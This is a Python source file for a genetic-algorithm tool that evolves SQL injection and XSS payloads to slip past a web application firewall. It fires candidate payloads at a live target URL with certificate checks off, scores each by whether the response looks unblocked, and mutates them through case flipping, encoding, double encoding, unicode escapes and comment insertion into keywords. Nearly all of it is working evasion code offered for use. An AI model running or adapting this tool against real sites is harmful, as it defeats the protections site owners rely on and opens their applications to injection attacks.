"""
Genetic Algorithm for WAF Payload Bypass
Evolves payloads to evade WAF while preserving attack semantics.
"""
import random
import string
import aiohttp
import asyncio
import logging
from typing import List, Callable, Dict, Any, Optional
from dataclasses import dataclass
from urllib.parse import quote, quote_plus

logger = logging.getLogger(__name__)


@dataclass
class PayloadCandidate:
    payload: str
    fitness: float = 0.0

class GeneticBypass:
    def __init__(self, target_url: str, param_name: str = 'q',
                 method: str = 'GET', proxy: Optional[str] = None,
                 population_size: int = 50, generations: int = 30,
                 crossover_rate: float = 0.7, mutation_rate: float = 0.2):
        self.target_url = target_url
        self.param_name = param_name
        self.method = method.upper()
        self.proxy = proxy
        self.population_size = population_size
        self.generations = generations
        self.crossover_rate = crossover_rate
        self.mutation_rate = mutation_rate

        # Mutation operators
        self.operators = [
            self._mutate_case,
            self._mutate_whitespace,
            self._mutate_urlencode,
            self._mutate_double_encode,
            self._mutate_unicode_escape,
            self._mutate_comment_insertion,
        ]
        self.session: Optional[aiohttp.ClientSession] = None

    async def _init_session(self):
        if self.session is None:
            conn = aiohttp.TCPConnector(ssl=False)
            self.session = aiohttp.ClientSession(connector=conn)

    async def _send_request(self, payload: str) -> aiohttp.ClientResponse:
        await self._init_session()
        if self.method == 'GET':
            params = {self.param_name: payload}
            data = None
        else:
            params = None
            data = {self.param_name: payload}
        return await self.session.request(
            method=self.method,
            url=self.target_url,
            params=params,
            data=data,
            proxy=self.proxy,
            ssl=False
        )

    async def _fitness(self, candidate: PayloadCandidate) -> float:
        """Fitness = 100 for 200 OK with WAF bypass, lower for blocked/WAF page."""
        try:
            resp = await self._send_request(candidate.payload)
            body = await resp.text()
            status = resp.status
            # Heuristics for WAF block
            waf_keywords = ['blocked', 'waf', 'firewall', 'access denied', '403', 'captcha']
            if status == 200 and not any(kw in body.lower() for kw in waf_keywords):
                return 100.0  # ideal
            elif status == 403 or status == 406:
                return 20.0   # blocked but maybe close
            elif 400 <= status < 500:
                return 10.0
            else:
                return 0.0
        except Exception:
            return 0.0

    # --- Mutation operators ---
    def _mutate_case(self, payload: str) -> str:
        return ''.join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)

    def _mutate_whitespace(self, payload: str) -> str:
        spaces = [' ', '\t', '\n', '\r', '\v']
        return payload.replace(' ', random.choice(spaces))

    def _mutate_urlencode(self, payload: str) -> str:
        return quote(payload)

    def _mutate_double_encode(self, payload: str) -> str:
        return quote(quote(payload))

    def _mutate_unicode_escape(self, payload: str) -> str:
        return ''.join(f'\\u{ord(c):04x}' if random.random() < 0.2 else c for c in payload)

    def _mutate_comment_insertion(self, payload: str) -> str:
        # Insert /**/ inside SQL/XSS keywords
        keywords = ['SELECT', 'UNION', 'SCRIPT', 'ALERT']
        for kw in keywords:
            if kw in payload.upper():
                return payload.replace(kw, f'{kw[:2]}/**/{kw[2:]}')
        return payload

    def _mutate(self, payload: str) -> str:
        op = random.choice(self.operators)
        return op(payload)

    def _crossover(self, parent1: str, parent2: str) -> str:
        if len(parent1) < 2 or len(parent2) < 2:
            return parent1
        point = random.randint(1, min(len(parent1), len(parent2))-1)
        return parent1[:point] + parent2[point:]

    # --- GA Core ---
    async def evolve(self, seed_payloads: List[str]) -> PayloadCandidate:
        await self._init_session()
        # Initial population
        population = [PayloadCandidate(p) for p in seed_payloads]
        while len(population) < self.population_size:
            population.append(PayloadCandidate(random.choice(seed_payloads)))

        for gen in range(self.generations):
            # Evaluate fitness
            tasks = [self._fitness(c) for c in population]
            fitnesses = await asyncio.gather(*tasks)
            for cand, fit in zip(population, fitnesses):
                cand.fitness = fit

            # Sort and select elite
            population.sort(key=lambda x: x.fitness, reverse=True)
            logger.debug(f"Gen {gen}: best fitness = {population[0].fitness:.1f} payload={population[0].payload[:50]}")

            if population[0].fitness >= 99.0:
                break

            # Selection (tournament)
            new_pop = population[:2]  # keep top 2 elites
            while len(new_pop) < self.population_size:
                # Tournament selection
                t1, t2 = random.sample(population[:20], 2)
                parent1 = t1 if t1.fitness > t2.fitness else t2
                t1, t2 = random.sample(population[:20], 2)
                parent2 = t1 if t1.fitness > t2.fitness else t2

                if random.random() < self.crossover_rate:
                    child_payload = self._crossover(parent1.payload, parent2.payload)
                else:
                    child_payload = parent1.payload

                if random.random() < self.mutation_rate:
                    child_payload = self._mutate(child_payload)

                new_pop.append(PayloadCandidate(child_payload))
            population = new_pop

        await self.session.close()
        return population[0]
